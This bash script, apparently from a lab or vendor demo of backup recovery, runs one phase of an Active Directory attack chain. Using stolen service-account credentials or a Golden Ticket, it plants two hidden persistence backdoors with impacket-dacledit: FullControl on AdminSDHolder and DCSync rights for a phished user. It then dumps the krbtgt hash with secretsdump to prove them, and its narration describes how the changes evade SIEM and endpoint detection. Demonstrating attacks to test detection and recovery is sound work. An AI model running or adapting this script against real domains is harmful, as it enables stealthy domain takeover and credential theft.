#!/bin/bash
#
# Phase 4: ACL-Based Persistence (The Invisible Backdoor)
#
# Two backdoors planted using nothing but LDAP writes - no files dropped,
# no code executed on any monitored endpoint, no group membership changed:
#   A. AdminSDHolder FullControl for sally.clickall
#      (SDProp propagates it to every protected group within ~60 min)
#   B. DCSync replication rights delegated to sally.clickall on the domain root
#
# v2: dacledit auth now falls through NetBIOS NTLM -> FQDN NTLM -> LDAPS ->
#     Golden-Ticket Kerberos, and the script ABORTS LOUDLY if the LDAP write
#     fails (v1 printed success unconditionally).
#
# MITRE: T1098 (Account Manipulation), T1078.002 (Valid Accounts: Domain)
#
# For authorized OASIS lab / customer demo use only.
#

set -u

YELLOW='\033[1;33m'
GREEN='\033[0;32m'
CYAN='\033[0;36m'
RED='\033[0;31m'
WHITE='\033[1;37m'
BOLD='\033[1m'
NC='\033[0m'

: "${DOMAIN:=zaffrefashiongroup.com}"
: "${NETBIOS_DOMAIN:=ZAFFREFASHION}"
: "${DC_IP:=10.0.2.31}"
: "${DC_FQDN:=ZF-DC1.zaffrefashiongroup.com}"
: "${FOOTHOLD_USER:=sally.clickall}"
: "${FOOTHOLD_PASS:=P@ssw0rd}"
: "${LOOT_DIR:=$(pwd)/loot}"
mkdir -p "$LOOT_DIR"

SVC_CREDS="$LOOT_DIR/svc_sql-creds.txt"
BASE_DN="DC=$(echo "$DOMAIN" | sed 's/\./,DC=/g')"
ADMINSDHOLDER_DN="CN=AdminSDHolder,CN=System,$BASE_DN"
STATE_FILE="$LOOT_DIR/acl-persistence.txt"

echo -e "${CYAN}==================================================${NC}"
echo -e "${CYAN}  Phase 4: ACL-Based Persistence${NC}"
echo -e "${CYAN}==================================================${NC}"
echo ""

if [[ ! -f "$SVC_CREDS" ]]; then
    echo -e "${RED}[!] Missing $SVC_CREDS - run Phase 1 first.${NC}"
    exit 1
fi
source "$SVC_CREDS"
# Sanitize: strip CR that silently breaks LDAP binds
username="${username%$'\r'}"; password="${password%$'\r'}"

if [[ "${verified:-yes}" == "no" ]]; then
    echo -e "${RED}[!] WARNING: Phase 1 could not verify these credentials.${NC}"
    echo -e "${RED}    Password auth modes will likely fail; Kerberos mode may save you.${NC}"
    echo ""
fi

# --------------------------------------------------------------------------
# Auth fallthrough: find the FIRST dacledit mode that binds successfully.
# LDAP binds are stricter than SMB about the account string, and hardened
# DCs may reject password binds entirely - so we walk the modes.
# Sets: DACLEDIT_MODE, DACLEDIT_DESC, WRITER (account the change is
# attributed to in the directory / Rubrik activity log)
# --------------------------------------------------------------------------
WRITER=""
DACLEDIT_MODE=""
DACLEDIT_DESC=""

probe_auth() {
    # $1=mode label  $2=writer  $3=description  rest=dacledit args
    local label="$1" writer="$2" desc="$3"; shift 3
    local out
    out=$(impacket-dacledit -action read -target-dn "$BASE_DN" "$@" 2>&1)
    if echo "$out" | grep -qiE 'DACL|ACE|Successfully|entry'; then
        DACLEDIT_MODE="$label"; WRITER="$writer"; DACLEDIT_DESC="$desc"
        return 0
    fi
    return 1
}

echo -e "${YELLOW}[*] Pre-flight: finding a working LDAP auth mode for dacledit...${NC}"

GOLDEN_TICKET="$LOOT_DIR/${FOOTHOLD_USER}.ccache"

probe_auth "ntlm-netbios" "$username" "password auth (NetBIOS domain)" \
    "$NETBIOS_DOMAIN/$username:$password@$DC_FQDN" -dc-ip "$DC_IP" ||
probe_auth "ntlm-fqdn" "$username" "password auth (FQDN domain)" \
    "$DOMAIN/$username:$password@$DC_FQDN" -dc-ip "$DC_IP" ||
probe_auth "ldaps" "$username" "password auth over LDAPS" \
    -use-ldaps "$NETBIOS_DOMAIN/$username:$password@$DC_FQDN" -dc-ip "$DC_IP" ||
{
    if [[ -f "$GOLDEN_TICKET" ]]; then
        export KRB5CCNAME="$GOLDEN_TICKET"
        probe_auth "kerberos-gt" "$FOOTHOLD_USER" "Golden Ticket (Kerberos, no password)" \
            -k -no-pass "$FOOTHOLD_USER@$DC_FQDN" -dc-ip "$DC_IP"
    else
        false
    fi
}

if [[ -z "$DACLEDIT_MODE" ]]; then
    echo -e "${RED}==================================================================${NC}"
    echo -e "${RED}${BOLD}  PRE-FLIGHT FAILED: cannot bind LDAP as $username${NC}"
    echo -e "${RED}==================================================================${NC}"
    echo ""
    echo -e "  All auth modes were rejected. Most likely causes:"
    echo -e "    ${YELLOW}1.${NC} Stale creds: Phase 1 hardcodes svc_sql's password into"
    echo -e "       $SVC_CREDS - re-run Phase 1 if the lab was rebuilt."
    echo -e "    ${YELLOW}2.${NC} svc_sql's password actually changed - check ADUC."
    echo -e "    ${YELLOW}3.${NC} DC blocks NTLM LDAP binds AND no Golden Ticket found."
    echo -e "       Run Phase 3 first, then re-run this phase."
    echo ""
    echo -e "  Manual test:"
    echo -e "    ${WHITE}impacket-dacledit -action read -target-dn \"$BASE_DN\" \\${NC}"
    echo -e "    ${WHITE}    \"$NETBIOS_DOMAIN/$username:<password>@$DC_FQDN\" -dc-ip $DC_IP${NC}"
    exit 1
fi

echo -e "${GREEN}    OK - binding via: $DACLEDIT_DESC${NC}"
echo -e "${CYAN}    Changes will be attributed to: ${BOLD}$WRITER${NC}"
echo ""

# Wrapper: run dacledit with the winning mode; die loudly on failure.
run_dacledit() {
    # $1=logfile  rest=dacledit args (action/target/rights)
    local logf="$1"; shift
    local out rc
    case "$DACLEDIT_MODE" in
        ntlm-netbios)
            out=$(impacket-dacledit "$@" -dc-ip "$DC_IP" \
                "$NETBIOS_DOMAIN/$username:$password@$DC_FQDN" 2>&1) ;;
        ntlm-fqdn)
            out=$(impacket-dacledit "$@" -dc-ip "$DC_IP" \
                "$DOMAIN/$username:$password@$DC_FQDN" 2>&1) ;;
        ldaps)
            out=$(impacket-dacledit -use-ldaps "$@" -dc-ip "$DC_IP" \
                "$NETBIOS_DOMAIN/$username:$password@$DC_FQDN" 2>&1) ;;
        kerberos-gt)
            export KRB5CCNAME="$GOLDEN_TICKET"
            out=$(impacket-dacledit -k -no-pass "$@" -dc-ip "$DC_IP" \
                "$FOOTHOLD_USER@$DC_FQDN" 2>&1) ;;
    esac
    rc=$?
    echo "$out" | tee "$logf" | grep -v '^$' | tail -6
    if ! echo "$out" | grep -qiE 'successfully|DACL modified|written'; then
        echo ""
        echo -e "${RED}==================================================================${NC}"
        echo -e "${RED}${BOLD}  LDAP WRITE FAILED - backdoor NOT planted${NC}"
        echo -e "${RED}==================================================================${NC}"
        echo ""
        echo -e "  dacledit output is above. Do NOT continue to the proof step;"
        echo -e "  the backdoor does not exist yet."
        echo ""
        echo -e "  Common causes: replication of the ACE blocked by DC policy,"
        echo -e "  svc_sql's rights reduced since Phase 1, or token expired"
        echo -e "  (Kerberos mode: re-run Phase 3 for a fresh ticket)."
        exit 1
    fi
    return 0
}

echo -e "  Domain:      ${YELLOW}$DOMAIN${NC}"
echo -e "  DC:          ${YELLOW}$DC_FQDN${NC} ($DC_IP)"
echo -e "  Using:       ${YELLOW}$WRITER${NC} (privileged, via $DACLEDIT_DESC)"
echo -e "  Beneficiary: ${YELLOW}$FOOTHOLD_USER${NC} (plain domain user)"
echo ""
echo -e "${WHITE}${BOLD}  Why ACLs instead of group membership:${NC}"
echo ""
echo -e "  Adding Sally to Domain Admins is what a ${RED}careless${NC} attacker does."
echo -e "  Every SIEM on the planet alerts on privileged group changes."
echo -e "  MDI watches them. Helpdesk tickets get auto-created."
echo ""
echo -e "  So attackers don't touch groups. They write ${BOLD}ACL entries${NC} -"
echo -e "  permissions buried in directory objects that almost nobody"
echo -e "  audits. Sally stays a nobody in every group report you run,"
echo -e "  while quietly holding the keys to everything."
echo ""
read -p "Press Enter to plant backdoor A: AdminSDHolder..."

# ==========================================================================
# BACKDOOR A: AdminSDHolder FullControl
# ==========================================================================
echo ""
echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-dacledit -action write -rights FullControl${NC}"
echo -e "    ${CYAN}Purpose:${NC}   Grant $FOOTHOLD_USER FullControl over AdminSDHolder"
echo -e "    ${CYAN}Target:${NC}    $ADMINSDHOLDER_DN"
echo -e "    ${CYAN}Auth:${NC}      $WRITER ($DACLEDIT_DESC)"
echo -e "    ${CYAN}Mechanic:${NC}  SDProp (Security Descriptor Propagator) runs every"
echo -e "               ~60 minutes and copies AdminSDHolder's ACL onto every"
echo -e "               protected object: Domain Admins, Enterprise Admins,"
echo -e "               Schema Admins, Administrators, krbtgt, and more."
echo ""
sleep 1

run_dacledit "$LOOT_DIR/acl-adminsdholder.log" \
    -action write -rights FullControl \
    -principal "$FOOTHOLD_USER" \
    -target-dn "$ADMINSDHOLDER_DN"

echo ""
echo -e "${GREEN}[+] Backdoor A planted: $FOOTHOLD_USER has FullControl on AdminSDHolder${NC}"
echo ""
echo -e "${CYAN}  Within one SDProp cycle, that ACE is stamped onto every protected${NC}"
echo -e "${CYAN}  group in the domain. Sally can then reset any DA's password,${NC}"
echo -e "${CYAN}  add anyone to Domain Admins, remove anyone from it.${NC}"
echo ""
echo -e "  ${YELLOW}Survives:${NC}  Sally's password reset"
echo -e "  ${YELLOW}Survives:${NC}  Sally being removed from every group (she's in none)"
echo -e "  ${YELLOW}Survives:${NC}  Deleting and re-creating 'Domain Admins' membership"
echo -e "  ${YELLOW}Visible to:${NC} Almost nobody. Check ADUC -> Member Of. Sally is clean."
echo ""
read -p "Press Enter to plant backdoor B: DCSync rights via ACL..."

# ==========================================================================
# BACKDOOR B: DCSync rights on the domain root
# ==========================================================================
echo ""
echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-dacledit -action write -rights DCSync${NC}"
echo -e "    ${CYAN}Purpose:${NC}   Grant $FOOTHOLD_USER replication rights on the domain root"
echo -e "               (Replicating Directory Changes + Replicating Directory"
echo -e "               Changes All - the two rights DCSync requires)"
echo -e "    ${CYAN}Target:${NC}    $BASE_DN"
echo -e "    ${CYAN}Auth:${NC}      $WRITER ($DACLEDIT_DESC)"
echo ""
sleep 1

run_dacledit "$LOOT_DIR/acl-dcsync-rights.log" \
    -action write -rights DCSync \
    -principal "$FOOTHOLD_USER" \
    -target-dn "$BASE_DN"

echo ""
echo -e "${GREEN}[+] Backdoor B planted: $FOOTHOLD_USER can now DCSync${NC}"
echo ""
read -p "Press Enter to PROVE it - DCSync krbtgt as Sally, a plain user..."

# ==========================================================================
# PROOF: DCSync as Sally - no Domain Admin, no svc_sql, just the ACL
# ==========================================================================
echo ""
echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-secretsdump -just-dc-user krbtgt (as $FOOTHOLD_USER)${NC}"
echo -e "    ${CYAN}Purpose:${NC}   Prove a plain domain user can now replicate the directory"
echo -e "    ${CYAN}Auth:${NC}      $FOOTHOLD_USER : $FOOTHOLD_PASS (phished in Phase 1)"
echo -e "    ${CYAN}Note:${NC}      Sally is in ${BOLD}zero${NC} privileged groups. Check if you like."
echo ""
sleep 1

PROOF_OUT=$(impacket-secretsdump -just-dc-user "$NETBIOS_DOMAIN/krbtgt" \
    "$NETBIOS_DOMAIN/$FOOTHOLD_USER:$FOOTHOLD_PASS@$DC_FQDN" \
    -dc-ip "$DC_IP" 2>&1 | tee "$LOOT_DIR/acl-dcsync-proof.log" | grep -E 'krbtgt|error|Error' | head -8)
echo "$PROOF_OUT"

echo ""
if echo "$PROOF_OUT" | grep -qE 'krbtgt:[0-9]+:[a-f0-9]{32}'; then
    echo -e "${RED}==================================================================${NC}"
    echo -e "${RED}${BOLD}        A NOBODY JUST REPLICATED THE DIRECTORY${NC}"
    echo -e "${RED}==================================================================${NC}"
    echo ""
    echo -e "  Sally - marketing user, no admin rights, in no privileged"
    echo -e "  group - just pulled the ${BOLD}krbtgt hash${NC} from the DC."
    echo ""
    echo -e "  The attacker no longer needs svc_sql at all. You could reset"
    echo -e "  svc_sql's password, disable it, delete it - the backdoor is"
    echo -e "  an ACL entry, not an account."
else
    echo -e "${RED}==================================================================${NC}"
    echo -e "${RED}${BOLD}  PROOF FAILED: Sally could not DCSync${NC}"
    echo -e "${RED}==================================================================${NC}"
    echo ""
    echo -e "  The ACE writes reported success but the proof failed."
    echo -e "  Check $LOOT_DIR/acl-dcsync-proof.log - possible causes:"
    echo -e "    ${YELLOW}1.${NC} Sally's password differs from \$FOOTHOLD_PASS"
    echo -e "    ${YELLOW}2.${NC} The write went to a different DC than $DC_IP and"
    echo -e "       replication hasn't converged - wait a minute, retry"
    echo -e "    ${YELLOW}3.${NC} DACL read masking hid a failed write (re-run Phase 4)"
    echo ""
    echo -e "  ${YELLOW}Do NOT claim the backdoor works in a demo until this passes.${NC}"
    exit 1
fi
echo ""

# --- Save state for post-ADFR verification (Test 3) ---
cat > "$STATE_FILE" << EOF
backdoor_a=adminsdholder_fullcontrol
backdoor_b=dcsync_rights_domain_root
principal=$FOOTHOLD_USER
writer=$WRITER
auth_mode=$DACLEDIT_MODE
adminsdholder_dn=$ADMINSDHOLDER_DN
domain_root_dn=$BASE_DN
planted_at=$(date -u +%Y-%m-%dT%H:%M:%SZ)
EOF

echo -e "${CYAN}  Detection recap - what just fired on your side:${NC}"
echo -e "    ${GREEN}▸${NC} CrowdStrike on the DC:        nothing (no process, no file)"
echo -e "    ${GREEN}▸${NC} CrowdStrike on jump server:   nothing (we never touched it)"
echo -e "    ${GREEN}▸${NC} Group membership alerts:      nothing (no group changed)"
echo -e "    ${GREEN}▸${NC} MDI group watches:            nothing"
echo -e "    ${YELLOW}▸${NC} Event 5136 (if DS auditing):  one line, buried in thousands"
echo ""
echo -e "${CYAN}  ...but:${NC} Rubrik's immutable activity log caught the change,"
echo -e "${CYAN}  attributed to ${BOLD}$WRITER${NC}, timestamped. That's your recovery-"
echo -e "${CYAN}  point evidence for Test 3.${NC}"
echo ""
echo -e "${GREEN}[+] State saved for post-recovery verification: $STATE_FILE${NC}"
